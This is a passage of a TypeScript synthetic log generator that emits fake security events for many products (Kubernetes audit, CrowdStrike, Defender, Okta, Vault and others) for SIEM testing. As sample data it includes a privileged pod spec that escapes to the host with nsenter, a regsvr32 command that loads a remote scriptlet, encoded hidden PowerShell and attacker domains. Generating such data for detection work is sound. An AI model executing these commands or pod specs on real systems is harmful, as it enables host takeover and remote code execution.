    const cats = ["Search Engines and Portals","Business and Economy","Social Networking","Malware Sites","Streaming Media","News and Media","Health","Finance","Education","Gambling","Adult Content"];
    const threat = action==="Block"?pick(["Malware","Phishing","Spyware","Adware","-","-"]):"None";
    return `${t} act=${action} reason=${pick(["Policy","Security","Content","Bandwidth"])} src=${src} dst=${dst} srcport=${port()} dstport=${pick([80,443,8080])} dhost=${domain()} reqmethod=${pick(["GET","GET","POST","PUT"])} reqsize=${rand(100,9999)} respcode=${pick([200,200,200,301,302,403,404,500])} respsize=${rand(100,999999)} urlcat="${pick(cats)}" dlpdict="${pick(["Credit Cards","SSN","PII","-","-"])}" threat="${threat}" urlsupcat="${pick(cats)}" appname="${pick(["General Browsing","Office 365","Google Workspace","Slack","Zoom","Salesforce"])}" appclass="${pick(["Business Productivity","Social Media","General Internet"])}" user=${u}@company.com department="${pick(["Engineering","Finance","HR","Sales","Operations"])}" location="${pick(["Corporate HQ","Branch Office","Remote"])}" company="Company Corp"`;
  },

  // ── Kubernetes ────────────────────────────────────────────────────────────────
  "kube:apiserver:audit": () => {
    const attack = isPrivilegedPodDue();
    const verb = attack ? "create" : pick(["get","get","list","watch","create","delete","patch","update"]);
    const resource = attack ? "pods" : pick(["pods","secrets","configmaps","deployments","services","nodes","namespaces","serviceaccounts","rolebindings","clusterrolebindings"]);
    const ns = pick(["default","kube-system","monitoring","production","staging","kube-public"]);
    const username = attack ? user() : pick(["system:admin",`system:serviceaccount:${ns}:default`,user(),"system:kube-scheduler","system:kube-controller-manager"]);
    const podName = `debug-${hex(5)}`;
    const status = attack ? 201 : verb==="delete"||resource==="secrets"?pick([200,200,403,404]):pick([200,200,201,404]);
    return JSON.stringify({
      kind: "Event", apiVersion: "audit.k8s.io/v1",
      level: attack ? "RequestResponse" : pick(["Metadata","Request","RequestResponse"]),
      auditID: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`,
      stage: "ResponseComplete",
      requestURI: `/api/v1/namespaces/${ns}/${resource}${verb==="get"?"/"+pick(["nginx-deployment","redis-master","app-config","db-secret","frontend-svc"]):""}`,
      verb, user: { username, groups: [pick(["system:masters","system:authenticated","system:unauthenticated"])] },
      sourceIPs: [ip()], userAgent: pick([`kubectl/v1.29.0 (linux/amd64) kubernetes/3f7a50f`,`kube-apiserver/v1.29.0 (linux/amd64)`,ua()]),
      objectRef: { resource, namespace: ns, name: attack ? podName : pick(["nginx-deployment","redis-master","app-config","db-secret","frontend-svc",""]), apiVersion: "v1", apiGroup: resource==="deployments"||resource==="replicasets"?"apps":"" },
      responseStatus: { metadata: {}, code: status },
      requestObject: attack ? {
        kind: "Pod", apiVersion: "v1", metadata: { name: podName, namespace: ns },
        spec: {
          hostPID: true, hostNetwork: true,
          containers: [{ name: "shell", image: "alpine:3.19", command: ["nsenter","-t","1","-m","-u","-i","-n","sh"], securityContext: { privileged: true, runAsUser: 0 } }],
        },
      } : undefined,
      requestReceivedTimestamp: ms(), stageTimestamp: ms(),
      annotations: verb==="get"&&resource==="secrets"?{"authorization.k8s.io/decision":"allow","authorization.k8s.io/reason":"RBAC: allowed by ClusterRoleBinding"}:{},
    });
  },

  "docker:events": () => {
    const action = pick(["start","stop","die","create","destroy","pull","push","kill","exec_create","exec_start","health_status"]);
    const image = pick(["nginx:1.25","redis:7.2","postgres:16","node:20-alpine","python:3.11-slim","golang:1.21-alpine","ubuntu:22.04","alpine:3.19","grafana/grafana:latest","prom/prometheus:latest"]);
    return JSON.stringify({
      status: action, id: hex(64),
      from: image, Type: "container",
      Action: action,
      Actor: {
        ID: hex(64),
        Attributes: { name: `${pick(["web","api","db","cache","worker","scheduler","monitor"])}-${rand(1,99)}`, image, maintainer: "team@company.com" }
      },
      scope: "local", time: Math.floor(Date.now()/1000), timeNano: Date.now()*1000000,
      exitCode: action==="die"?pick([0,1,137,143]):undefined,
      signal: action==="kill"?pick(["SIGTERM","SIGKILL","SIGHUP"]):undefined,
    });
  },

  // ── EDR ───────────────────────────────────────────────────────────────────────
  "crowdstrike:falcon:json": () => {
    const eventType = pick(["ProcessRollup2","DnsRequest","NetworkConnectIP4","UserLogon","DetectionSummaryEvent","SyntheticProcessRollup2","PeFileWritten","SuspiciousProcess"]);
    const computer = pick(WIN_HOSTS); const u = user();
    const procs = ["C:\\Windows\\System32\\cmd.exe","C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","C:\\Windows\\System32\\wscript.exe","C:\\Windows\\System32\\mshta.exe","C:\\Windows\\SysWOW64\\regsvr32.exe","C:\\Windows\\System32\\rundll32.exe","C:\\Users\\Public\\Downloads\\update.exe"];
    if (eventType==="DetectionSummaryEvent") return JSON.stringify({
      EventType: eventType, timestamp: Date.now(), UTCTimestamp: ms(),
      ComputerName: computer, UserName: u, LocalIP: iip(), MachineDomain: "CORP",
      Tactic: pick(["Malware","Credential Access","Defense Evasion","Lateral Movement","Execution","Persistence"]),
      Technique: pick(MITRE), TechniqueId: pick(MITRE),
      Objective: pick(["Falcon Detection Method","Keep Access","Break Out","Gain Intelligence"]),
      PatternDispositionDescription: pick(["Detection,Prevent","Detect,Kill Process","Detection","Prevent Execution"]),
      FileName: pick(["mimikatz.exe","cobalt_strike.exe","meterpreter.exe","powercat.ps1","Invoke-Mimikatz.ps1"]),
      FilePath: pick(["C:\\Users\\Public\\","C:\\Temp\\","C:\\Windows\\Temp\\","C:\\ProgramData\\"]),
      SHA256HashData: hex(64), MD5HashData: hex(32),
      CommandLine: pick([`powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc ${hex(64)}`,`cmd.exe /c net user /domain`,`regsvr32.exe /s /u /i:http://${eip()}/file.sct scrobj.dll`]),
      ParentCommandLine: pick(WIN_PROCS), Severity: rand(60,100), SeverityName: pick(["High","Critical"]),
      DetectionDescription: pick(["Malicious PowerShell","Credential Theft Tool","Lateral Movement","Process Injection"]),
      PatternDispositionFlags: { "Detect":true, "Prevent": Math.random()>0.5 },
      NetworkAccesses: [{ LocalAddress: iip(), RemoteAddress: eip(), RemotePort: pick([443,4444,8080,9001]) }],
    });
    return JSON.stringify({
      EventType: eventType, timestamp: Date.now(), ComputerName: computer, UserName: u,
      FileName: pick(procs).split("\\").pop(), FilePath: pick(procs.map(p=>p.substring(0,p.lastIndexOf("\\")))),
      MD5HashData: hex(32), SHA256HashData: hex(64),
      SourceProcessId: rand(1000,65534), TargetProcessId: rand(1000,65534),
      SourceIpAddress: iip(), DestinationIpAddress: ip(), DestinationPort: pick([80,443,445,3389,22,4444]),
      DomainName: Math.random()<0.3?pick(["malware-c2.net","update-cdn.xyz","beacon.evil.com"]):domain(),
    });
  },

  "ms:defender:atp": () => {
    const category = pick(["Malware","Ransomware","SuspiciousActivity","DefenseEvasion","CredentialAccess","LateralMovement","Persistence","Collection"]);
    const u = user(); const computer = pick(WIN_HOSTS);
    return JSON.stringify({
      timestamp: ms(), machineId: hex(40),
      computerDnsName: `${computer.toLowerCase()}.corp.local`,
      osPlatform: pick(["Windows10","Windows11","WindowsServer2019","WindowsServer2022"]),
      osVersion: pick(["10.0.19045","10.0.22621","10.0.17763"]),
      alertId: `da${hex(16)}`, title: pick([
        "Suspicious PowerShell commandline","Credential dumping via LSASS","Cobalt Strike beacon","Suspicious scheduled task creation","Malicious script execution","Suspected ransomware activity","Pass-the-hash attack","Suspicious process injection"]),
      category, severity: pick(["Low","Medium","High","High","Critical"]),
      status: pick(["New","InProgress","Resolved"]), classification: pick(["TruePositive","FalsePositive","InformationalExpectedActivity","",""]),
      determination: pick(["Malware","SecurityTesting","Phishing","LineOfBusinessApplication",""]),
      assignedTo: u, mitreTechniques: [pick(MITRE),pick(MITRE)],
      investigationState: pick(["Benign","Malicious","SuspiciousActivity","PendingApproval","TerminatedBySystem"]),
      detectionSource: pick(["WindowsDefenderAv","WindowsDefenderAtp","WindowsDefenderEdr","Custom"]),
      relatedUser: { userName: u, domainName: "CORP" },
      machineGroup: pick(["Windows Workstations","Windows Servers","Domain Controllers"]),
      entities: [
        { entityType: "File", sha256: hex(64), fileName: pick(["mimikatz.exe","payload.exe","script.ps1","lsass.dmp"]), filePath: pick(["C:\\Temp\\","C:\\Users\\Public\\Downloads\\","C:\\Windows\\Temp\\"]) },
        { entityType: "Process", processId: rand(1000,65534), commandLine: pick([`powershell.exe -NoP -NonI -Enc ${hex(32)}`,`cmd.exe /c whoami /all`]) },
        { entityType: "User", accountName: u, domainName: "CORP", sid: sid() },
      ],
      remediationStatus: pick(["None","Remediated","NotRemediated","AutomaticallyRemediated"]),
    });
  },

  "sentinelone:activity": () => {
    const u = user(); const computer = pick([...LINUX_HOSTS,...WIN_HOSTS]);
    const classification = pick(["Malware","PUA","Ransomware","Benign","Suspicious","Exploit"]);
    return JSON.stringify({
      createdAt: ms(), updatedAt: ms(),
      id: `${rand(1000000,9999999)}`,
      type: rand(1,100), primaryDescription: pick([
        "Threat detected on endpoint","Suspicious PowerShell activity","Lateral movement detected",
        "Ransomware behavior detected","PUP/PUA detected","Exploit attempt blocked"]),
      data: {
        accountName: "Company Corp", agentComputerName: computer,
        agentId: hex(40), agentVersion: `${rand(20,23)}.${rand(1,4)}.${rand(1000,9999)}`,
        agentOsType: computer.startsWith("WIN")||computer.startsWith("LAPTOP")||computer.startsWith("WORKSTATION")?"windows":"linux",
        agentOsName: pick(["Windows 10","Windows 11","Ubuntu 22.04","RHEL 8","CentOS 7"]),
        username: u, threatClassification: classification,
        threatClassificationSource: pick(["Engine","Cloud","Static AI","Behavioral AI","Policy"]),
        threatName: pick(["EICAR-Test-File","Mirai.Gen","WannaCry","AgentTesla","Emotet","CobaltStrike.Beacon","Meterpreter.Gen","Generic.Suspicious","PowerShell.Downloader"]),
        threatFilePath: pick([`/tmp/${hex(8)}.sh`,`C:\\Temp\\${hex(8)}.exe`,`/var/tmp/payload`,`C:\\Users\\Public\\${hex(6)}.bat`]),
        fileContentHash: hex(64), sha1: hex(40), md5: hex(32),
        engineVersion: `${rand(1,5)}.${rand(0,9)}.${rand(0,9)}`,
        mitigationStatus: pick(["mitigated","not_mitigated","not_mitigated","marked_as_benign"]),
        mitigationStatusDescription: pick(["Quarantine","Kill","Remediated","User marked as benign"]),
        networkStatus: pick(["connected","not_applicable","disconnected"]),
        indicators: [
          { category: pick(["PERSISTENCE","EXECUTION","DEFENSE_EVASION","CREDENTIAL_ACCESS"]), description: pick(["Scheduled task created","Suspicious process execution","LSASS memory read","Registry run key modified"]), ids: [rand(10000,99999)], tactics: [pick(["Persistence","Execution","DefenseEvasion"])], mitre_tactic_url: `https://attack.mitre.org/tactics/TA${rand(1001,1009)}`, technique_id: pick(MITRE) }
        ],
      },
    });
  },

  // ── Identity ──────────────────────────────────────────────────────────────────
  "OktaIM2:log": () => {
    const attack = nextMfaAttackStep();
    const eventType = attack?.eventType ?? pick(["user.session.start","user.authentication.sso","user.lifecycle.create","user.lifecycle.deactivate","policy.evaluate_sign_on","security.threat.detected","user.account.lock","group.user_membership.add","user.mfa.factor.update","app.oauth2.token.grant.access_token"]);
    const u = attack?.user ?? user(); const srcIp = attack ? eip() : ip();
    const outcome = attack ? "SUCCESS" : eventType.includes("threat")||eventType.includes("lock")?pick(["FAILURE","DENIED"]):pick(["SUCCESS","SUCCESS","SUCCESS","FAILURE"]);
    return JSON.stringify({
      eventType, actor: { id: `00u${hex(17)}`, type: "User", alternateId: `${u}@company.com`, displayName: u.charAt(0).toUpperCase()+u.slice(1)+" Smith" },
      client: { id: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`, ipAddress: srcIp, geographicalContext: { city: pick(["Shanghai","Beijing","Singapore","New York","London"]), country: pick(["CN","SG","US","GB"]) }, userAgent: { rawUserAgent: ua(), os: pick(["Windows","Mac OS X","Android","iOS"]), browser: pick(["CHROME","FIREFOX","SAFARI","EDGE","OTHER"]) }, zone: pick(["null","DefaultIpZone","TrustedZone"]) },
      device: { bound: Math.random()>0.5, managed: Math.random()>0.4, os: pick(["WINDOWS","MAC","IOS","ANDROID"]) },
      authenticationContext: { authenticationProvider: pick(["OKTA_AUTHENTICATION_PROVIDER","ACTIVE_DIRECTORY","LDAP"]), authenticationStep: 0, credentialProvider: pick(["OKTA_CREDENTIAL_PROVIDER","RSA","SYMANTEC"]), credentialType: pick(["OTP","PASSWORD","SIGNED_NONCE","EMAIL"]), issuer: [{ id: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`, type: "IDP" }], interface: "Okta SIGN_ON" },
      outcome: { result: outcome, reason: outcome==="FAILURE"?pick(["INVALID_CREDENTIALS","LOCKED_OUT","MFA_REQUIRED","NETWORK_ZONE_RESTRICTION",""]):undefined },
      published: ms(), severity: outcome==="FAILURE"?pick(["WARN","ERROR"]):"INFO",
      securityContext: { asNumber: rand(10000,99999), asOrg: pick(["CHINA UNICOM","CHINA TELECOM","AT&T","Comcast","Amazon"]), domain: domain(), isp: pick(["China Unicom","AT&T","Comcast"]), isProxy: Math.random()<0.1 },
      target: [{ id: `00u${hex(17)}`, type: "User", alternateId: `${u}@company.com`, displayName: u }],
    });
  },

  // ── Virtualization ────────────────────────────────────────────────────────────
  "vmware:esxi:syslog": () => {
    const t = ms();
    const h = pick(["esxi-host-01","esxi-host-02","esxi-host-03","vcenter-01"]);
    const vm = `VM-${pick(["web-prod","db-primary","app-server","jump-box","test-env"])}-${String(rand(1,99)).padStart(2,"0")}`;
    const opid = `opID=${hex(8)}-${hex(4)}-${rand(10,99)}`;
    const variants = [
      `${t} ${h} Hostd: info 'hostd' ${opid} ${pick(["vim.VirtualMachine.powerOn","vim.VirtualMachine.powerOff","vim.VirtualMachine.suspend","vim.VirtualMachine.clone","vim.VirtualMachine.migrate"])} vm: '${vm}' user: ${user()} : completed successfully`,
      `${t} ${h} Hostd: warning 'hostd' ${opid} vim.host.StorageSystem.markAsFlash device: vmhba${rand(0,3)}:C${rand(0,3)}:T${rand(0,5)}:L${rand(0,10)} operation failed`,
      `${t} ${h} vmkernel: cpu${rand(0,31)}:${rand(100000,999999)})MemSched: ${rand(10000,99999)}: total=${rand(1000,9999)}, free=${rand(0,999)}, balloon=${rand(0,999)}, swap=${rand(0,999)}`,
      `${t} ${h} Hostd: info 'hostd' ${opid} vim.host.NetworkSystem.updateNetworkConfig result: completed`,
      `${t} ${h} vpxa: info 'VpxaHalCnx' ${opid} [VpxaHalVmHostagent] ${rand(10,9999)}: HA: vm '${vm}' (${hex(32)}): ${pick(["configured","unconfigured","reset","error","poweroff","poweron"])}`,
      `${t} ${h} Hostd: error 'hostd' ${opid} HttpNfcLease: vim.fault.Timedout: The task was canceled or timed out. task: vim.VirtualMachine.export`,
    ];
    return pick(variants);
  },

  // ── SaaS ─────────────────────────────────────────────────────────────────────
  "salesforce:eventlogfile": () => {
    const t = ms(); const u = user();
    const eventType = pick(["Login","Logout","API","ReportRun","DashboardView","ContentDocumentLink","LightningPageView","URI","VisualforceRequest"]);
    const fields: Record<string,string> = {
      "Login":               `${t},${u},${ip()},Login,${pick(["Success","Success","Success","Failure"])},${rand(100,9999)},${pick(["Chrome","Firefox","Edge","Safari","API"])},${pick(["Windows","Mac OS","Linux"])},${rand(0,9999)},${pick(["standard","sso","oauth"])},${hex(32)},${rand(0,1)},${rand(1,100)}`,
      "API":                 `${t},${u},${ip()},API,Success,${rand(10,9999)},API,Unknown,${rand(0,9999)},${pick(["SOAP","REST","BULK","STREAMING"])},${hex(16)},${pick(["/services/data/v58.0/query","/services/data/v58.0/sobjects/Account","/services/async/58.0/job"])},${rand(100,9999)},${rand(0,99999)}`,
      "ReportRun":           `${t},${u},${ip()},ReportRun,${pick(["Success","Success","Failure"])},${rand(1000,99999)},${pick(["Chrome","Firefox"])},${pick(["Windows","Mac OS"])},${rand(0,9999)},${hex(15)},${pick(["Tabular","Summary","Matrix"])},${rand(1,9999)},${rand(1,99999)}`,
      "LightningPageView":   `${t},${u},${ip()},LightningPageView,Success,${rand(500,9999)},${pick(["Chrome","Firefox","Edge"])},${pick(["Windows","Mac OS"])},${rand(0,9999)},${pick(["/lightning/r/Account","lightning/r/Opportunity","lightning/r/Case"])}/view,${rand(100,9999)}`,
    };
    return fields[eventType] || `${t},${u},${ip()},${eventType},Success,${rand(100,9999)},${pick(["Chrome","API","Firefox"])},${pick(["Windows","Mac OS"])},${rand(0,9999)}`;
  },

  // ── Monitoring ────────────────────────────────────────────────────────────────
  "zabbix:alerts": () => {
    const t = ts(); const h = pick(LINUX_HOSTS);
    const status = pick(["PROBLEM","PROBLEM","PROBLEM","OK","RESOLVED"]);
    const problems = [
      { name: "High CPU utilization", val: `${rand(85,100)}%`, sev: "High" },
      { name: "Memory low", val: `${rand(1,10)}% free`, sev: "High" },
      { name: "Disk space critical /var", val: `${rand(90,99)}% used`, sev: "Disaster" },
      { name: "Service nginx is down", val: "0 (not running)", sev: "High" },
      { name: "Network interface eth0: High outbound traffic", val: `${rand(800,1000)} Mbps`, sev: "Warning" },
      { name: "Too many open files", val: String(rand(900000,999999)), sev: "Warning" },
      { name: "Postgres replication lag is high", val: `${rand(30,300)}s`, sev: "Average" },
      { name: "SSL certificate expires in less than 30 days", val: `${rand(1,29)} days`, sev: "Warning" },
      { name: "ICMP ping to gateway failed", val: "1 (lost packets)", sev: "High" },
    ];
    const p = pick(problems);
    return `${t} Zabbix server [${rand(1,9)}]: ${status} Name: ${p.name} Host: ${h} Severity: ${p.sev} Operational data: ${p.val} Item value: ${p.val} Duration: ${rand(1,9999)}s EventID: ${rand(100000,999999)}`;
  },

  "elasticsearch:log": () => {
    const t = ts();
    const loggers = ["o.e.c.r.a.AllocationService","o.e.x.s.a.AuthenticationService","o.e.n.Node","o.e.c.s.MasterService","o.e.i.s.IndicesService","o.e.m.j.JvmGcMonitorService","o.e.cluster.ClusterModule","o.e.indices.recovery.RecoverySourceHandler"];
    const levels = ["INFO","INFO","INFO","WARN","ERROR","DEBUG"];
    const msgs = [
      `[${pick(LINUX_HOSTS)}] Cluster health status changed from [YELLOW] to [GREEN] (reason: [shards started [[${pick(["logs","metrics","events","traces"])}-${rand(20240101,20260101)}][${rand(0,4)}]]])`,
      `[${pick(LINUX_HOSTS)}] failed shard on node [${hex(20)}][${pick(LINUX_HOSTS)}][${rand(0,4)}]: sending shard-started`,
      `GC overhead: overhead: [${(Math.random()*50+50).toFixed(0)}%], spent: [${rand(500,9000)}ms], collections: [${rand(1,20)} gc/${rand(1,5)}s]`,
      `authentication of [user] with id [${hex(20)}] and username [${user()}] was rejected`,
      `recovered [${rand(1,100)}] indices into cluster_state`,
      `updating number_of_replicas to [${rand(0,3)}] for indices [${pick(["logs","metrics","events"])}-*]`,
      `[${pick(["logs","metrics","events","traces"])}-${rand(20240101,20260101)}/${rand(0,4)}] Primary shard is not active or isn't assigned to a known node.`,
    ];
    return `[${t}][${pick(levels)}][${pick(loggers)}] ${pick(msgs)}`;
  },

  // ── ITSM ─────────────────────────────────────────────────────────────────────
  "snow:incident": () => JSON.stringify({
    sys_id: hex(32), number: `INC${rand(1000000,9999999)}`,
    opened_at: ms(), updated_on: ms(),
    state: pick(["1","1","2","3","6","7"]),
    state_label: pick(["New","New","In Progress","On Hold","Resolved","Closed"]),
    short_description: pick(["Production database server is unreachable","VPN authentication failures spike - possible brute force","Application performance degradation after deployment","Email delivery delays > 30 min","Network connectivity issues in Building A","User accounts unable to authenticate to O365","SSL certificate expired on api.company.com","Ransomware alert on LAPTOP-FIN-007","SIEM correlation rule triggering false positives"]),
    description: pick(["Multiple users reporting inability to access the application. Error logs show DB connection timeouts.","Security monitoring detected 500+ failed auth attempts in the last 5 minutes from external IP.","CPU usage spiked to 100% following v2.4.1 deployment. Rolling back in progress."]),
    priority: pick(["1 - Critical","1 - Critical","2 - High","3 - Moderate","4 - Low"]),
    impact: pick(["1 - High","2 - Medium","3 - Low"]),
    urgency: pick(["1 - High","2 - Medium","3 - Low"]),
    category: pick(["Software","Hardware","Network","Security","Availability","Performance"]),
    subcategory: pick(["Operating System","Email","Database","Connectivity","Authentication","Web Application"]),
    opened_by: user(), assigned_to: user(),
    assignment_group: pick(["NOC","SOC","DB Admins","Network Ops","App Dev","IT Helpdesk"]),
    cmdb_ci: pick(["web-prod-01","db-primary-01","api-server-01","vpn-gw-01","WIN-DC01"]),
    resolved_at: Math.random()>0.5?ms():null,
    comments: `[code]Issue first observed at ${ts()}. Initial investigation started.[/code]`,
    work_notes: `Checked monitoring dashboards. ${pick(["Memory","CPU","Disk","Network"])} utilization at ${rand(85,100)}%.`,
  }),

  // ── Network ───────────────────────────────────────────────────────────────────
  "cisco:meraki": () => {
    const t = ts(); const h = pick(["meraki-mx-01","meraki-ms-01","meraki-mr-01"]);
    const type = pick(["flows","urls","ids-alerts","events","security_filtering_file_scanned"]);
    if (type==="ids-alerts") return `${t} ${h} ids-alerts priority=${rand(1,3)} timestamp=${(Date.now()/1000|0)}.${rand(100,999)} dhost=${[...Array(6)].map(()=>hex(2)).join(":")} direction=${pick(["ingress","egress"])} protocol=${pick(["tcp","udp"])} src=${eip()} dst=${iip()} message: ${pick(["ET SCAN Nmap SYN Scan","ET TROJAN Possible Cobalt Strike Beacon","ET WEB_SERVER SQL Injection Attempt UNION","ET MALWARE Win32/Trickbot CnC Beacon","ET POLICY PE EXE or DLL Windows file download HTTP","SURICATA HTTP Response abnormal chunked for /transfer-encoding"])}`;
    if (type==="security_filtering_file_scanned") return `${t} ${h} security_filtering_file_scanned url='https://${domain()}${uri()}' sha256='${hex(64)}' disposition='${pick(["clean","malicious","unknown","clean","clean"])}' action='${pick(["allowed","blocked","allowed","allowed"])}' src=${iip()} dst=${eip()}`;
    return `${t} ${h} flows src=${iip()} dst=${eip()} mac=${[...Array(6)].map(()=>hex(2)).join(":")} protocol=${pick(["tcp","udp","icmp"])} sport=${port()} dport=${pick([80,443,22,53,3389,445,8080])} pattern: ${pick(["1 all","deny","0 allow"])}`;
  },

  // ── PAM ───────────────────────────────────────────────────────────────────────
  "cyberark:epv:audit": () => {
    const t = ts(); const u = user();
    const auditCode = rand(100,999);
    const actions = ["Logon","Logoff","Retrieve password","Change password","Create safe","Add account","Delete account","Rename safe","Update policy","Check out password","Check in password","Access account"];
    const action = pick(actions);
    const safes = ["Privileged-Unix-Root","Windows-Admin","Database-SA","Network-Enable","AWS-Root","Domain-Admins","Break-Glass"];
    const accounts = ["root@db-primary-01",`administrator@${pick(WIN_HOSTS)}`,`sa@sql-prod-01`,`enable@fw-ext-01`,`admin@vcenter-01`];
    return `${t} AuditCode=${auditCode} AuditDesc="${action}" Issuer="${u}" Station="${ip()}" File="${pick(["Unix","Windows Server","Database","Network Device","Cloud"])}" Safe="${pick(safes)}" Folder="Root" Object="${pick(accounts)}" Address="${ip()}" Database="" ${pick(["Succeeded","Succeeded","Succeeded","Failed"])} Reason="${pick(["","Normal","Scheduled rotation","Manual request","Policy violation",""])}"`;
  },

  "hashicorp:vault:audit": () => {
    const reqType = pick(["request","response"]);
    const u = user();
    const path = pick(["secret/data/prod/db_password","secret/data/aws_keys","auth/token/create","auth/ldap/login/"+u,"pki/issue/company-cert","database/creds/app-role","kv/data/api_keys","sys/audit","auth/approle/login"]);
    const op = pick(["read","read","write","delete","list","create","renew"]);
    const hasError = Math.random()<0.1;
    return JSON.stringify({
      time: ms(), type: reqType,
      auth: { client_token: reqType==="response"?hex(26):hex(26), accessor: hex(26), display_name: u, policies: [pick(["default","developer","ops","admin","read-only"])], token_policies: ["default"], metadata: { username: u, org: "company" }, remaining_uses: 0, entity_id: hex(32), token_type: pick(["service","batch","service"]), token_ttl: rand(3600,86400), token_issue_time: ms() },
      request: { id: `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`, operation: op, mount_type: pick(["kv","pki","database","auth","sys"]), client_token: hex(26), client_token_accessor: hex(26), path, data: op==="write"?{ "ttl": `${rand(1,24)}h`, "num_uses": rand(1,10) }:null, wrap_ttl: 0, headers: {}, remote_address: ip(), remote_port: port() },
      response: reqType==="response"?{ mount_type: pick(["kv","pki","database"]), data: hasError?null:{ lease_duration: rand(3600,86400), renewable: true, data: path.includes("creds")?{ username: `v-${hex(8)}`, password: hex(32) }:{} }, errors: hasError?[`1 error occurred:\n\t* permission denied`]:[] }:undefined,
      error: hasError?`permission denied`:"",
    });
  },
};

// ── Main export ───────────────────────────────────────────────────────────────
let nextStanza = 0;

/** Returns exactly batchSize events, taking turns between the enabled stanzas across calls. */
export function generateEvents(
  enabledStanzas: Set<string>,
  batchSize: number
): HecEvent[] {
  const active = STANZAS.filter(s => enabledStanzas.has(s.name));
  if (active.length === 0 || batchSize === 0) return [];
  const result: HecEvent[] = [];
  for (let i = 0; i < batchSize; i++) {
    const stanza = active[nextStanza++ % active.length];
    const gen = generators[stanza.sourcetype];
    result.push({
      index: stanza.index, sourcetype: stanza.sourcetype,
      host: host(), source: stanza.name,
      event: gen ? gen() : `${ts()} synthetic event from ${stanza.name}`,
    });
  }
  return result;
}
